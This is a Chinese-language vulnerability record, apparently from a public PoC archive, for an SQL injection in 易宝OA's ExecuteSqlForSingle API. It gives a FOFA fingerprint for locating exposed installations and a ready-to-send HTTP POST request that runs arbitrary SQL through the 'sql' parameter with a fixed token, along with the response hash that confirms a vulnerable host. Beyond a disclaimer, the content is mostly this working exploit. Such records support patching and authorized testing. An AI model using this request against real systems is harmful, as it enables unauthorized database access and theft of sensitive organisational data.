---
title: 易宝OA ExecuteSqlForSingle SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 易宝
product: 易宝OA
published: '2023-08-22'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=738300
biupoc_url: https://poc.biu.life/ti/yD-cp9Lc1TZQbMUU33ngDrlUT9CEZqBjRV_I1oQSw81ZvFlsaKR6W0B3MbrTQD8xUaVcyzbqOmYF2OBxUHleDU-Un0iSBgw
references:
- https://www.ddpoc.com/DVB-2023-4986.html
---

# 易宝OA ExecuteSqlForSingle SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yD-cp9Lc1TZQbMUU33ngDrlUT9CEZqBjRV_I1oQSw81ZvFlsaKR6W0B3MbrTQD8xUaVcyzbqOmYF2OBxUHleDU-Un0iSBgw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：易宝OA
- **收录日期**：2023-08-22
- **PoC 状态**：Public

## 描述

易宝OA是一款功能非常全面的移动办公软件。该软件存在SQL注入漏洞，攻击者可以获取数据库权限以获取更多敏感信息。

## PoC

```http
## 易宝OA ExecuteSqlForSingle SQL注入漏洞



## fofa

```

"顶讯科技"

```



## poc

```

POST /api/system/ExecuteSqlForSingle HTTP/1.1

Host: IP:PORT

Content-Type: application/x-www-form-urlencoded

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36

Content-Length: 103



token=zxh&sql=select substring(sys.fn_sqlvarbasetostr(HashBytes('MD5','123456')),3,32)&strParameters

```

发送poc 在返回包中存在 `e10adc3949ba59abbe56e057f20f883e` 字符为存在漏洞
```

独立文件：[`pocs/2023/2023_易宝oa-executesqlforsingle-sql注入漏洞.http`](../../pocs/2023/2023_易宝oa-executesqlforsingle-sql注入漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=738300
- https://www.ddpoc.com/DVB-2023-4986.html
